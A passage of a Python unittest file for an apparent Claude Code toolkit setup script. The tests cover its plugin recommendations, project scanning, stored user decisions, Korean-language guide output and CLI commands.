        self.assertEqual(self.status("accepted"), ("partial", True))
        self.assertEqual(self.status(seen=True), ("partial", True))
        self.assertEqual(self.status("declined"), ("declined", False))

    def test_unreadable_settings_are_unknown(self):
        for text in ('{"permissions": ', "[]", '{"permissions": {"deny": "x"}}'):
            self.write_settings(text)
            self.assertEqual(setup.template_states(self.project), {}, text)
            self.assertEqual(self.status("accepted"), ("accepted", False), text)
        (self.project / ".claude" / "settings.json").write_bytes(b'{"x": "\xb0"}')
        self.assertEqual(setup.template_states(self.project), {})

    def test_template_id_is_in_the_catalog(self):
        _, entries, _ = catalog._load(CATALOG)
        templates = {e["id"] for e in entries if e["kind"] == "template"}
        self.assertEqual(set(setup.TEMPLATE_RULES), templates)


class MatchedTest(unittest.TestCase):
    def build(self, entries, matched, chosen=("docs",), state=None, installed=None, show_all=False):
        return build_recommendations(
            entries, CATEGORIES, list(chosen), state or empty_state(), installed, show_all, matched=matched
        )

    def test_matched_entries_skip_rejected_and_unsignaled(self):
        entries = [
            signaled(entry("s", ["web"], "try"), "package:@sentry/*"),
            signaled(entry("r", ["web"], "rejected"), "package:@sentry/*"),
            signaled(entry("n", ["web"]), "package:nope"),
            entry("plain", ["web"]),
        ]
        found = found_with(packages=["@sentry/nextjs", "@sentry/node"])
        self.assertEqual(setup.matched_entries(entries, found), {"s": ["@sentry/nextjs", "@sentry/node"]})

    def test_category_clues_project_only(self):
        categories = [
            {"id": "web", "name": "웹", "group": "project", "signals": ["package:next", "file:*.tsx"]},
            {"id": "game", "name": "게임", "group": "project", "signals": ["file:project.godot"]},
            {"id": "docs", "name": "문서", "group": "project"},
            {"id": "planning", "name": "기획", "group": "common", "signals": ["package:next"]},
        ]
        found = found_with(packages=["next"], paths=["src/a.tsx", "src/b.tsx"])
        self.assertEqual(setup.category_clues(categories, found), [{"id": "web", "name": "웹", "clues": ["next", "src/a.tsx"]}])

    def test_matched_go_to_own_section_not_categories(self):
        entries = [entry("a", ["docs"]), entry("s", ["docs"], "try"), entry("g", ["game"], "watch"),
                   entry("r", ["docs"], "rejected")]
        result = self.build(entries, {"g": ["project.godot"], "s": ["@sentry/nextjs"], "r": ["x"]})
        self.assertEqual([i["id"] for i in result["matched"]], ["s", "g"])
        self.assertEqual(result["matched"][0]["clues"], ["@sentry/nextjs"])
        self.assertEqual(set(by_id(result)), {"a"})

    def test_matched_status(self):
        ids = ("seen", "cat-declined", "shown-declined", "acc")
        state = empty_state()
        state["seen"] = {i: "try" for i in ids + ("inst",)}
        state["decisions"] = {"cat-declined": "declined", "shown-declined": "declined", "acc": "accepted"}
        state["matched_shown"] = ["shown-declined"]
        entries = [entry(i, ["docs"], "try") for i in ids] + [plugin("inst", ["docs"], "try")]
        matched = {e["id"]: ["x"] for e in entries}
        result = self.build(entries, matched, state=state, installed={"inst@market"})
        self.assertEqual(
            {i["id"]: (i["status"], i["ask"]) for i in result["matched"]},
            {
                "seen": ("seen", True),
                "cat-declined": ("declined", True),
                "shown-declined": ("declined", False),
                "acc": ("accepted", False),
                "inst": ("installed", False),
            },
        )
        again = self.build(entries, matched, state=state, show_all=True)
        self.assertTrue({i["id"]: i["ask"] for i in again["matched"]}["shown-declined"])

    def test_matched_methods_left_out_of_list(self):
        entries = [signaled(entry("m", ["game"], kind="method"), "package:x"), signaled(plugin("p", ["game"]), "package:x")]
        result = build_recommendations(entries, CATEGORIES, [], empty_state(), None, False,
                                       setup.matched_entries(entries, found_with(packages=["x"])))
        self.assertEqual([i["id"] for i in result["matched"]], ["p"])
        self.assertEqual(result["method_count"], 1)

    def test_state_without_matched_shown_still_works(self):
        state = {"categories": [], "decisions": {"e": "declined"}, "seen": {"e": "watch"}}
        [item] = self.build([entry("e", ["docs"], "watch")], {"e": ["x"]}, state=state)["matched"]
        self.assertEqual((item["status"], item["ask"]), ("declined", True))


class GuideMethodsTest(unittest.TestCase):
    def test_guide_methods_grades_order_and_watch(self):
        entries = [
            entry("t", ["docs"], "try", kind="method"), entry("r", ["docs"], kind="method"),
            entry("w", ["planning"], "watch", kind="method"), entry("x", ["docs"], "rejected", kind="method"),
            entry("g", ["game"], kind="method"), plugin("p", ["docs"]),
        ]
        got = setup.guide_methods(entries, CATEGORIES, ["docs"], empty_state(), None)
        self.assertEqual([c["id"] for c in got["categories"]], ["docs"])
        self.assertEqual([i["id"] for i in got["categories"][0]["items"]], ["r", "t"])
        self.assertEqual((got["matched"], got["watch"]), ([], ["W"]))

    def test_guide_methods_item_fields(self):
        m = entry("m", ["docs"], kind="method")
        m["start"] = "m 시작"
        m["sources"] = ["https://m.example", "https://other.example"]
        [item] = setup.guide_methods([m], CATEGORIES, ["docs"], empty_state(), None)["categories"][0]["items"]
        self.assertEqual(item, {"id": "m", "name": "M", "verdict": "recommended", "summary": "m 설명",
                                "start": "m 시작", "home": "https://m.example", "new": False})

    def test_guide_methods_matched_on_top_once(self):
        entries = [signaled(entry("m", ["docs"], kind="method"), "package:x")]
        got = setup.guide_methods(entries, CATEGORIES, ["docs"], empty_state(), {"m": ["x"]})
        self.assertEqual([(i["id"], i["clues"]) for i in got["matched"]], [("m", ["x"])])
        self.assertEqual(got["categories"], [])

    def test_guide_methods_matched_watch_left_out(self):
        entries = [signaled(entry("m", ["game"], "watch", kind="method"), "package:x")]
        got = setup.guide_methods(entries, CATEGORIES, ["docs"], empty_state(), {"m": ["x"]})
        self.assertEqual((got["matched"], got["categories"], got["watch"]), ([], [], []))

    def test_guide_new_mark_only_after_first_setup(self):
        entries = [entry("old", ["docs"], kind="method"), entry("fresh", ["docs"], kind="method")]
        first = setup.guide_methods(entries, CATEGORIES, ["docs"], empty_state(), None)
        self.assertFalse(any(i["new"] for c in first["categories"] for i in c["items"]))
        state = empty_state()
        state["seen"] = {"old": "recommended"}
        again = setup.guide_methods(entries, CATEGORIES, ["docs"], state, None)
        self.assertEqual({i["id"]: i["new"] for c in again["categories"] for i in c["items"]},
                         {"old": False, "fresh": True})


class GuideTest(unittest.TestCase):
    def test_guide_tools_skip_methods_and_rejected(self):
        state = empty_state()
        state["decisions"] = {"m": "accepted", "old": "accepted", "x": "accepted", "d": "declined"}
        entries = [entry("m", ["docs"], kind="method"), plugin("old", ["docs"], "try"), plugin("new", ["docs"]),
                   plugin("x", ["docs"], "rejected"), plugin("d", ["docs"])]
        got = setup.guide_tools(entries, state, ["new", "gone", "old"])
        self.assertEqual([i["id"] for i in got], ["new", "old"])

    def test_guide_tools_skip_declined_this_run(self):
        state = empty_state()
        state["decisions"] = {"old": "accepted", "keep": "accepted"}
        entries = [plugin("old", ["docs"]), plugin("keep", ["docs"])]
        got = setup.guide_tools(entries, state, [], ["old"])
        self.assertEqual([i["id"] for i in got], ["keep"])
        text = setup.guide(entries, CATEGORIES, ["docs"], state, [], None, "2026-12-08", declined=["old"])
        self.assertEqual(text["tools"], 1)
        self.assertNotIn("### OLD", text["text"])

    def test_guide_install_text_keeps_project_scope(self):
        def tool(id, install):
            return entry(id, ["docs"], kind="plugin", install=install, scope="project")
        entries = [
            tool("a", "claude plugin install a@m (먼저 x가 있어야 한다)"),
            tool("b", "claude plugin marketplace add o/b 다음에 claude plugin install b@b"),
            tool("c", "클로드 안에서 /plugin install c@m 다음에 /reload-plugins"),
            tool("d", "claude plugin install d@m --scope project, 그다음 /d:setup"),
        ]
        lines = {i["id"]: i["install"] for i in setup.guide_tools(entries, empty_state(), ["a", "b", "c", "d"])}
        self.assertEqual(lines["a"], "claude plugin install a@m --scope project (먼저 x가 있어야 한다)")
        self.assertEqual(lines["b"], "claude plugin marketplace add o/b 다음에 claude plugin install b@b --scope project")
        self.assertEqual(lines["c"], "클로드 안에서 /plugin install c@m 다음에 /reload-plugins (이 프로젝트에만 까는 것을 권한다)")
        self.assertEqual(lines["d"], "claude plugin install d@m --scope project, 그다음 /d:setup")

    def test_guide_install_lines(self):
        entries = [plugin("p", ["docs"]),
                   entry("t", ["security"], kind="template", install="python3 plugins/toolkit/x.py"),
                   entry("o", ["docs"], kind="tool", install="npm install o")]
        lines = {i["id"]: i["install"] for i in setup.guide_tools(entries, empty_state(), ["p", "t", "o"])}
        self.assertEqual(lines["p"], "`claude plugin install p@market`")
        self.assertEqual(lines["t"], setup.TEMPLATE_INSTALL)
        self.assertNotIn("plugins/toolkit", setup.TEMPLATE_INSTALL)
        self.assertEqual(lines["o"], "npm install o")

    def test_guide_install_line_keeps_project_scope(self):
        p = plugin("p", ["docs"])
        p["scope"] = "project"
        [item] = setup.guide_tools([p], empty_state(), ["p"])
        self.assertEqual(item["install"], "`claude plugin install p@market --scope project`")

    def test_guide_text_sections(self):
        m = entry("m", ["docs"], kind="method")
        m["start"] = "`/m` 친다"
        m["sources"] = ["https://m.example"]
        p = plugin("p", ["docs"])
        p["start"] = "p 시작"
        p["grants"] = "훅이 하나 돈다"
        got = setup.guide([m, p], CATEGORIES, ["docs"], empty_state(), ["p"], None, "2026-12-08")
        lines = got["text"].splitlines()
        self.assertEqual(lines[0], "# 이 프로젝트의 클로드 코드 안내")
        for line in (
            "`/toolkit:setup`이 2026-12-08에 썼다. 세팅을 다시 실행하면 통째로 새로 쓰므로, 고쳐 쓴 내용은 사라진다.",
            "고른 분야: 문서·콘텐츠. 늘 같이 보는 분야: 기획·설계, 코드 품질, git·협업, 보안, 클로드 설정, 팀·역할 나누기와 자동화.",
            "항목마다 더 알고 싶으면 `/toolkit:ask 이름`으로 물어본다.",
            "## 고른 도구 (1개)", "이미 깔았으면 까는 법은 건너뛴다.", "### P · 플러그인 · 추천", "p 설명",
            "- 시작: p 시작", "- 깔면 생기는 일: 훅이 하나 돈다", "- 까는 법: `claude plugin install p@market`",
            "## 깔 것 없이 쓰는 법 (1개)", "### 문서·콘텐츠", "- **M** · 추천 — m 설명",
            "  - 시작: `/m` 친다", "  - 본거지: https://m.example",
        ):
            self.assertIn(line, lines)
        self.assertLess(got["text"].index("## 고른 도구"), got["text"].index("## 깔 것 없이 쓰는 법"))
        self.assertFalse(any(l.startswith("- 본거지") for l in lines))   # p는 출처가 없다
        self.assertEqual((got["tools"], got["methods"]), (1, 1))
        self.assertNotIn("깔림", got["text"])
        self.assertTrue(got["text"].endswith("\n"))

    def test_guide_text_skips_missing_grants(self):
        p = plugin("p", ["docs"])
        p.pop("grants", None)
        got = setup.guide([p], CATEGORIES, ["docs"], empty_state(), ["p"], None, "2026-12-08")
        self.assertEqual(got["tools"], 1)
        self.assertNotIn("깔면 생기는 일", got["text"])

    def test_guide_text_matched_new_and_watch(self):
        state = empty_state()
        state["seen"] = {"other": "watch"}
        m = signaled(entry("m", ["game"], "try", kind="method"), "package:x")
        w = entry("w", ["docs"], "watch", kind="method")
        got = setup.guide([m, w], CATEGORIES, ["docs"], state, [], {"m": ["x"]}, "2026-12-08")
        lines = got["text"].splitlines()
        self.assertIn("### 이 프로젝트에 맞는 것", lines)
        self.assertIn("- **M** · 써 볼 만함 — m 설명 (쓰는 것: `x`) (새로 들어옴)", lines)
        self.assertIn("지켜보기인 방법 1개는 넣지 않았다: W", lines)
        self.assertEqual(got["methods"], 1)

    def test_guide_text_empty_sections(self):
        got = setup.guide([], CATEGORIES, [], empty_state(), [], None, "2026-12-08")
        self.assertIn("고른 분야: 없음. ", got["text"])
        self.assertIn("고른 도구가 없다.", got["text"])
        self.assertIn("넣을 방법이 없다.", got["text"])
        self.assertNotIn("이미 깔았으면", got["text"])
        self.assertEqual((got["tools"], got["methods"]), (0, 0))


class MatchedRenderTest(unittest.TestCase):
    def view(self, entries, matched, chosen=("docs",), state=None, installed=None, show_all=False):
        result = build_recommendations(
            entries, CATEGORIES, list(chosen), state or empty_state(), installed, show_all, matched=matched
        )
        return setup.render(result)

    def test_render_matched_section_first(self):
        entries = [entry("a", ["docs"]), plugin("s", ["web"], "try"), entry("w", ["game"], "watch"),
                   plugin("i", ["web"], "watch")]
        matched = {"s": ["@sentry/nextjs", "x" * 50, "third"], "w": ["a`b**c**\n[l](u)"], "i": ["y"]}
        view = self.view(entries, matched, installed={"i@market"})
        text = view["text"]
        lines = text.splitlines()
        self.assertEqual(lines[0], "### 이 프로젝트가 쓰는 것")
        self.assertIn(f"- **1** 써 볼 만함 · S — s 설명 (쓰는 것: `@sentry/nextjs`, `…{'x' * 39}`)", lines)
        self.assertIn("- **2** 지켜보기 · W — w 설명 (쓰는 것: `ab**c**[l](u)`)", lines)
        self.assertIn("설치됨: I", lines)
        self.assertLess(text.index("설치됨: I"), text.index("### 깔 것"))
        self.assertEqual((view["numbers"], view["installed"]), (["s", "w", "a"], ["i"]))

    def test_matched_section_with_only_installed(self):
        view = self.view([plugin("i", ["web"], "watch"), plugin("p", ["docs"])], {"i": ["y"]}, installed={"i@market"})
        self.assertEqual(view["text"].splitlines()[:4], ["### 이 프로젝트가 쓰는 것", "", "설치됨: I", ""])

    def test_matched_note_for_declined_elsewhere(self):
        state = empty_state()
        state["decisions"] = {"e": "declined"}
        state["seen"] = {"e": "watch"}
        view = self.view([entry("e", ["web"], "watch")], {"e": ["expo"]}, state=state)
        self.assertIn("- **1** 지켜보기 · E — e 설명 (쓰는 것: `expo`) (지난번에 거절함)", view["text"].splitlines())

    def test_matched_declinable_any_grade_but_not_accepted(self):
        state = empty_state()
        state["decisions"] = {"acc": "accepted"}
        state["seen"] = {"acc": "watch"}
        entries = [entry("w", ["docs"], "watch"), entry("t", ["docs"], "try"), entry("acc", ["docs"], "watch"),
                   entry("cw", ["docs"], "watch")]
        view = self.view(entries, {"w": ["x"], "t": ["x"], "acc": ["x"]}, state=state, show_all=True)
        self.assertEqual(sorted(view["numbers"]), ["acc", "cw", "t", "w"])
        self.assertEqual(sorted(view["declinable"]), ["t", "w"])

    def test_long_text_shrinks_in_order(self):
        entries = [entry("ct", ["docs"], "try"), entry("mr", ["docs"]), entry("mt", ["docs"], "try"),
                   entry("mw", ["docs"], "watch")]
        result = build_recommendations(
            entries, CATEGORIES, ["docs"], empty_state(), None, False, matched={"mr": ["x"], "mt": ["x"], "mw": ["x"]}
        )

        def text_at(limit):
            with mock.patch.object(setup, "TEXT_LIMIT", limit):
                view = setup.render(result)
            self.assertEqual(view["numbers"], ["mr", "mt", "mw", "ct"])
            return view["text"]

        full = text_at(10 ** 6)
        for shown in ("[문서·콘텐츠] CT — ", "써 볼 만함 · MT — ", "지켜보기 · MW — "):
            self.assertIn(shown, full)
        step1 = text_at(len(full) - 1)
        self.assertIn("- **4** [문서·콘텐츠] CT", step1.splitlines())
        self.assertIn("써 볼 만함 · MT — ", step1)
        self.assertIn("지켜보기 · MW — ", step1)
        step2 = text_at(len(step1) - 1)
        self.assertIn("- **3** 지켜보기 · MW", step2.splitlines())
        self.assertIn("써 볼 만함 · MT — ", step2)
        step3 = text_at(len(step2) - 1)
        self.assertIn("- **2** 써 볼 만함 · MT", step3.splitlines())
        self.assertIn("- **1** 추천 · MR — mr 설명 (쓰는 것: `x`)", step3.splitlines())
        step4 = text_at(len(step3) - 1)
        self.assertIn("- **1** 추천 · MR — mr 설명", step4.splitlines())
        self.assertEqual(text_at(0), step4)


class ShrinkNotesTest(unittest.TestCase):
    def test_last_step_drops_notes_on_name_only_lines(self):
        state = empty_state()
        state["decisions"] = {"r": "accepted", "w": "accepted", "mw": "accepted"}
        entries = [plugin("r", ["docs"]), plugin("w", ["docs"], "watch"), plugin("mw", ["docs"], "watch")]
        result = build_recommendations(entries, CATEGORIES, ["docs"], state, set(), False, matched={"mw": ["x"]})
        note = "(지난번에 골랐는데 아직 안 깔림)"
        before = setup._draw(result, 4)["text"].splitlines()
        after = setup._draw(result, 5)["text"].splitlines()
        self.assertIn(f"- **1** 지켜보기 · MW {note}", before)
        self.assertIn(f"- **3** [문서·콘텐츠] W {note}", before)
        self.assertIn("- **1** 지켜보기 · MW", after)
        self.assertIn("- **3** [문서·콘텐츠] W", after)
        self.assertIn(f"- **2** [문서·콘텐츠] R — r 설명 {note}", after)


class StateTest(unittest.TestCase):
    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.project = Path(self._tmp.name)
        self.state_path = self.project / ".claude" / "toolkit-setup.json"

    def write_state(self, text):
        self.state_path.parent.mkdir(parents=True, exist_ok=True)
        self.state_path.write_text(text, encoding="utf-8")

    def entries(self):
        return [
            entry("a", ["docs"]),
            entry("b", ["docs"], "watch"),
            entry("c", ["game"]),
            entry("d", ["planning"], "watch"),
            entry("r", ["docs"], "rejected"),
        ]

    def test_load_state_missing_and_corrupt(self):
        self.assertEqual(load_state(self.project), (empty_state(), None))
        self.write_state("{")
        state, warning = load_state(self.project)
        self.assertEqual(state, empty_state())
        self.assertTrue(warning)

    def test_corrupt_state_warning_says_choices_cannot_be_saved(self):
        self.write_state("{")
        _, warning = load_state(self.project)
        self.assertIn(str(self.state_path), warning)
        self.assertIn("기록하지 못한다", warning)

    def test_record_writes_expected_json(self):
        path = record(self.project, self.entries(), CATEGORIES, ["docs"], ["a"], ["b"], "2026-12-07")
        self.assertEqual(path, self.state_path)
        self.assertEqual(
            json.loads(path.read_text(encoding="utf-8")),
            {
                "categories": ["docs"],
                "decisions": {"a": "accepted", "b": "declined"},
                "seen": {"a": "recommended", "b": "watch", "d": "watch"},
                "matched_shown": [],
                "updated": "2026-12-07",
            },
        )

    def test_record_keeps_old_decisions(self):
        self.write_state(json.dumps({"categories": ["game"], "decisions": {"x": "declined"}, "seen": {"x": "watch"}}))
        record(self.project, self.entries(), CATEGORIES, ["docs"], ["a"], [], "2026-12-07")
        data = json.loads(self.state_path.read_text(encoding="utf-8"))
        self.assertEqual(data["decisions"], {"x": "declined", "a": "accepted"})
        self.assertEqual(data["seen"]["x"], "watch")

    def test_record_marks_matched_seen_and_shown(self):
        entries = self.entries() + [entry("m", ["game"], "watch")]
        record(self.project, entries, CATEGORIES, ["docs"], [], ["m"], "2026-12-08", matched={"m": ["x"]})
        data = json.loads(self.state_path.read_text(encoding="utf-8"))
        self.assertEqual((data["seen"]["m"], data["decisions"]["m"], data["matched_shown"]), ("watch", "declined", ["m"]))
        record(self.project, entries, CATEGORIES, ["docs"], [], [], "2026-12-08", matched={"c": ["y"], "m": ["x"]})
        data = json.loads(self.state_path.read_text(encoding="utf-8"))
        self.assertEqual(data["matched_shown"], ["m", "c"])
        self.assertEqual(data["seen"]["c"], "recommended")

    def test_record_skips_method_decisions(self):
        entries = self.entries() + [entry("mm", ["docs"], kind="method")]
        record(self.project, entries, CATEGORIES, ["docs"], ["mm", "a"], [], "2026-12-08", matched={"mm": ["x"]})
        data = json.loads(self.state_path.read_text(encoding="utf-8"))
        self.assertEqual(data["decisions"], {"a": "accepted"})
        self.assertEqual((data["seen"]["mm"], data["matched_shown"]), ("recommended", []))

    def test_old_state_without_matched_shown(self):
        self.write_state(json.dumps({"categories": [], "decisions": {"e": "declined"}, "seen": {"e": "watch"}}))
        state, warning = load_state(self.project)
        self.assertIsNone(warning)
        self.assertEqual(state["matched_shown"], [])
        self.assertEqual(state["decisions"], {"e": "declined"})

    def test_state_with_bad_matched_shown_is_corrupt(self):
        self.write_state(json.dumps({"categories": [], "decisions": {}, "seen": {}, "matched_shown": "e"}))
        state, warning = load_state(self.project)
        self.assertTrue(warning)
        self.assertEqual(state, empty_state())

    def test_record_refuses_unknown_id_and_corrupt_file(self):
        with self.assertRaises(SetupError):
            record(self.project, self.entries(), CATEGORIES, ["docs"], ["nope"], [], "2026-12-07")
        self.assertFalse(self.state_path.exists())
        self.write_state("{")
        with self.assertRaises(SetupError):
            record(self.project, self.entries(), CATEGORIES, ["docs"], ["a"], [], "2026-12-07")
        self.assertEqual(self.state_path.read_text(encoding="utf-8"), "{")


class CommandLineTest(unittest.TestCase):
    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.project = Path(self._tmp.name)

    def run_main(self, *args, runner=None):
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            code = setup.main([str(a) for a in args], runner=runner or fake_runner(error=FileNotFoundError("claude")))
        return code, out.getvalue()

    def test_recommend_cli_knows_what_is_already_here(self):
        """진짜 목록으로: 계정에서 온 것, 꺼 둔 것, 규칙이 다 든 권한 틀은 번호를 받지 않는다."""
        settings = self.project / ".claude" / "settings.json"
        settings.parent.mkdir()
        shutil.copy(ROOT / "plugins/toolkit/templates/project/permissions-guard.json", settings)
        listing = [
            {"id": "superpowers@synced", "scope": "synced", "enabled": True},
            {"id": "security-guidance@claude-plugins-official", "scope": "user", "enabled": False},
        ]
        args = ("recommend", "--project", self.project, "--categories", "")
        code, out = self.run_main(*args, runner=fake_runner(json.dumps(listing)))
        self.assertEqual(code, 0, out)
        result = json.loads(out)
        self.assertEqual(result["warnings"], [])
        self.assertEqual(set(result["installed"]), {"superpowers", "permission-template"})
        self.assertEqual(result["installed_ids"], {"superpowers": "superpowers@synced"})
        self.assertFalse({"superpowers", "security-guidance", "permission-template"} & set(result["numbers"]))
        self.assertIn("`claude plugin enable security-guidance@claude-plugins-official`", result["text"])
        # 플러그인은 확인하지 못해도 권한 틀은 파일만 보면 안다
        result = json.loads(self.run_main(*args)[1])
        self.assertEqual(result["installed"], ["permission-template"])
        # 확인하지 말라고 하면 둘 다 보지 않는다
        result = json.loads(self.run_main(*args, "--no-installed-check")[1])
        self.assertEqual(result["installed"], [])

    def test_details_cli_reports_overlaps(self):
        code, out = self.run_main("details", "--ids", "feature-dev", "--installed", "superpowers,nope")
        self.assertEqual(code, 0, out)
        result = json.loads(out)
        self.assertEqual(set(result), {"items", "overlaps"})
        self.assertEqual([row["id"] for row in result["items"]], ["feature-dev"])
        self.assertEqual([[p["id"] for p in o["pair"]] for o in result["overlaps"]], [["feature-dev", "superpowers"]])
        code, out = self.run_main("details", "--ids", "superpowers")
        self.assertEqual(json.loads(out)["overlaps"], [])

    def test_recommend_cli_uses_saved_categories(self):
        state_path = self.project / ".claude" / "toolkit-setup.json"
        state_path.parent.mkdir()
        state_path.write_text(json.dumps({"categories": ["docs"], "decisions": {}, "seen": {}}), encoding="utf-8")
        code, out = self.run_main("recommend", "--project", self.project, "--no-installed-check")
        self.assertEqual(code, 0)
        result = json.loads(out)
        self.assertEqual(
            set(result),
            {"previous_categories", "chosen", "warnings", "text", "numbers", "declinable", "installed", "installed_ids",
             "off_ids", "method_count"},
        )
        self.assertEqual(result["chosen"], ["docs"])
        self.assertEqual(result["previous_categories"], ["docs"])
        self.assertEqual(result["warnings"], [])

    def test_recommend_warns_when_installed_check_fails(self):
        code, out = self.run_main("recommend", "--project", self.project, "--categories", "")
        self.assertEqual(code, 0)
        result = json.loads(out)
        self.assertEqual(result["chosen"], [])
        self.assertEqual(len(result["warnings"]), 1)

    def test_recommend_output_for_all_categories_fits(self):
        every = ",".join(c["id"] for c in CATEGORIES if c["group"] == "project")
        code, out = self.run_main("recommend", "--project", self.project, "--categories", every, "--no-installed-check")
        self.assertEqual(code, 0)
        self.assertLess(len(out), 30000)
        self.assertTrue(json.loads(out)["numbers"])

    def run_catalog(self, folder, *args):
        return self.run_main("--catalog", folder, "recommend", "--project", self.project, "--no-installed-check", *args)

    def test_recommend_output_fits_at_full_caps(self):
        for rest in ("watch", "try"):
            with self.subTest(rest=rest):
                folder = full_catalog(self.project / f"catalog-{rest}", rest=rest)
                every = ",".join(c["id"] for c in CATEGORIES if c["group"] == "project")
                code, out = self.run_catalog(folder, "--categories", every)
                self.assertEqual(code, 0, out)
                self.assertLess(len(out), 30000)
                self.assertEqual(len(json.loads(out)["numbers"]), 12 * len(CATEGORIES))

    def test_recommend_output_fits_at_full_caps_with_notes(self):
        names = ["a" * 45, "b" * 45]
        every = ",".join(c["id"] for c in CATEGORIES if c["group"] == "project")
        for rest in ("watch", "try"):
            for matched in (False, True):
                for decision in ("accepted", "declined"):
                    with self.subTest(rest=rest, matched=matched, decision=decision), tempfile.TemporaryDirectory() as tmp:
                        project = Path(tmp)
                        signals = [f"package:{n}" for n in names] if matched else None
                        folder = full_catalog(project / "catalog", rest=rest, signals=signals)
                        if matched:
                            (project / "package.json").write_text(json.dumps({"dependencies": {n: "1" for n in names}}))
                        ids = [p.stem for p in (folder / "entries").glob("*.md")]
                        (project / ".claude").mkdir()
                        (project / ".claude" / "toolkit-setup.json").write_text(json.dumps({
                            "categories": [], "decisions": {i: decision for i in ids},
                            "seen": {i: "watch" for i in ids}, "matched_shown": [],
                        }))
                        args = ["--catalog", folder, "recommend", "--project", project, "--categories", every]
                        if decision == "declined":
                            args.append("--all")
                        out = io.StringIO()
                        with contextlib.redirect_stdout(out):
                            code = setup.main([str(a) for a in args], runner=fake_runner("[]"))
                        self.assertEqual(code, 0, out.getvalue())
                        self.assertLess(len(out.getvalue()), 30000)
                        self.assertEqual(len(json.loads(out.getvalue())["numbers"]), 12 * len(CATEGORIES))

    def put(self, rel, text=""):
        path = self.project / rel
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(text, encoding="utf-8")

    def signal_catalog(self):
        other = tempfile.TemporaryDirectory()
        self.addCleanup(other.cleanup)
        entries = [
            signaled(plugin("sentry", ["quality"], "try"), "package:@sentry/*"),
            signaled(entry("godot", ["game"], "watch", kind="method"), "file:project.godot"),
            signaled(entry("rej", ["web"], "rejected"), "package:next"),
            entry("plain", ["docs"]),
        ]
        folder = write_catalog(Path(other.name) / "catalog", entries)
        return set_category_signals(folder, {"web": ["package:next"], "game": ["file:project.godot"]})

    def test_scan_cli_output(self):
        folder = self.signal_catalog()
        self.put("package.json", json.dumps({"dependencies": {"next": "1", "@sentry/nextjs": "1"}}))
        self.put("game/project.godot")
        code, out = self.run_main("--catalog", folder, "scan", "--project", self.project)
        self.assertEqual(code, 0, out)
        result = json.loads(out)
        self.assertEqual(
            set(result),
            {"previous_categories", "warnings", "existing", "truncated", "categories", "matches", "match_count", "summary"},
        )
        self.assertTrue(result["existing"])
        self.assertEqual(result["categories"], [
            {"id": "web", "name": "웹 서비스", "clues": ["next"]},
            {"id": "game", "name": "게임", "clues": ["game/project.godot"]},
        ])
        self.assertEqual(result["matches"], [
            {"id": "sentry", "name": "SENTRY", "verdict": "try", "kind": "plugin", "clues": ["@sentry/nextjs"]},
        ])
        self.assertEqual(result["match_count"], 1)
        code, out = self.run_main(
            "--catalog", folder, "record", "--project", self.project, "--categories", "", "--declined", "sentry,godot"
        )
        self.assertEqual(code, 0, out)
        code, out = self.run_main("--catalog", folder, "scan", "--project", self.project)
        self.assertEqual(json.loads(out)["matches"], [])
        code, out = self.run_main("--catalog", folder, "scan", "--project", self.project, "--all")
        self.assertEqual([m["id"] for m in json.loads(out)["matches"]], ["sentry"])

    @unittest.skipUnless(sys.platform.startswith("linux"), "UTF-8이 아닌 파일 이름을 만들 수 있는 곳은 리눅스다")
    def test_broken_file_names_do_not_stop_any_step(self):
        """맨 위 폴더 이름, 분야 근거, 안내 문서의 근거까지 깨진 이름이 가는 길을 모두 지난다."""
        folder = os.fsencode(self.project) + b"/\xb0\xa1"
        os.mkdir(folder)
        for name in (b"Dockerfile", b"requirements.txt", b"x.ipynb"):
            with open(folder + b"/" + name, "wb") as handle:
                handle.write(b"\xb0\xa1")
        script = str(ROOT / "plugins" / "toolkit" / "scripts" / "setup.py")
        for args in (["scan"], ["recommend", "--no-installed-check"], ["record"]):
            done = subprocess.run(
                [sys.executable, script, *args, "--project", str(self.project)], capture_output=True, timeout=60
            )
            self.assertEqual(done.returncode, 0, (args, done.stderr.decode("utf-8", "replace")))
        self.assertIn("??/x.ipynb", (self.project / ".claude" / "toolkit-guide.md").read_text(encoding="utf-8"))
        data = json.loads(self.run_main("scan", "--project", self.project)[1])
        self.assertIn("??/", data["summary"]["top_level"])
        self.assertEqual([c["clues"] for c in data["categories"] if c["id"] == "infra"], [["??/Dockerfile"]])

    def test_scan_cli_empty_project(self):
        code, out = self.run_main("--catalog", self.signal_catalog(), "scan", "--project", self.project)
        self.assertEqual(code, 0, out)
        result = json.loads(out)
        self.assertFalse(result["existing"])
        self.assertEqual((result["categories"], result["matches"], result["match_count"]), ([], [], 0))

    def test_recommend_shows_matched_and_does_not_repeat_scan_warnings(self):
        folder = self.signal_catalog()
        self.put("package.json", json.dumps({"dependencies": {"@sentry/nextjs": "1"}}))
        self.put("broken/package.json", "{")
        code, out = self.run_main("--catalog", folder, "scan", "--project", self.project)
        self.assertEqual(len(json.loads(out)["warnings"]), 1)
        code, out = self.run_catalog(folder, "--categories", "")
        self.assertEqual(code, 0, out)
        result = json.loads(out)
        self.assertEqual(result["warnings"], [])
        self.assertTrue(result["text"].startswith("### 이 프로젝트가 쓰는 것"))
        self.assertEqual(result["numbers"][0], "sentry")

    def test_recommend_output_fits_at_full_caps_with_all_matched(self):
        names = ["a" * 45, "b" * 45]
        folder = full_catalog(self.project / "catalog", rest="try", signals=[f"package:{n}" for n in names])
        self.put("package.json", json.dumps({"dependencies": {n: "1" for n in names}}))
        every = ",".join(c["id"] for c in CATEGORIES if c["group"] == "project")
        code, out = self.run_catalog(folder, "--categories", every)
        self.assertEqual(code, 0, out)
        self.assertLess(len(out), 30000)
        result = json.loads(out)
        self.assertEqual(len(result["numbers"]), 12 * len(CATEGORIES))
        self.assertEqual(result["text"].count(" · " + "가" * 60 + " — "), 3 * len(CATEGORIES))
        code, out = self.run_main("--catalog", folder, "scan", "--project", self.project)
        self.assertEqual(code, 0, out)
        self.assertLess(len(out), 30000)
        self.assertEqual(json.loads(out)["match_count"], 12 * len(CATEGORIES))

    def test_record_cli_writes_guide(self):
        code, out = self.run_main(
            "record", "--project", self.project, "--categories", "", "--accepted", "", "--declined", ""
        )
        self.assertEqual(code, 0, out)
        result = json.loads(out)
        self.assertEqual(set(result), {"written", "guide", "tools", "methods"})
        self.assertTrue(Path(result["written"]).is_file())
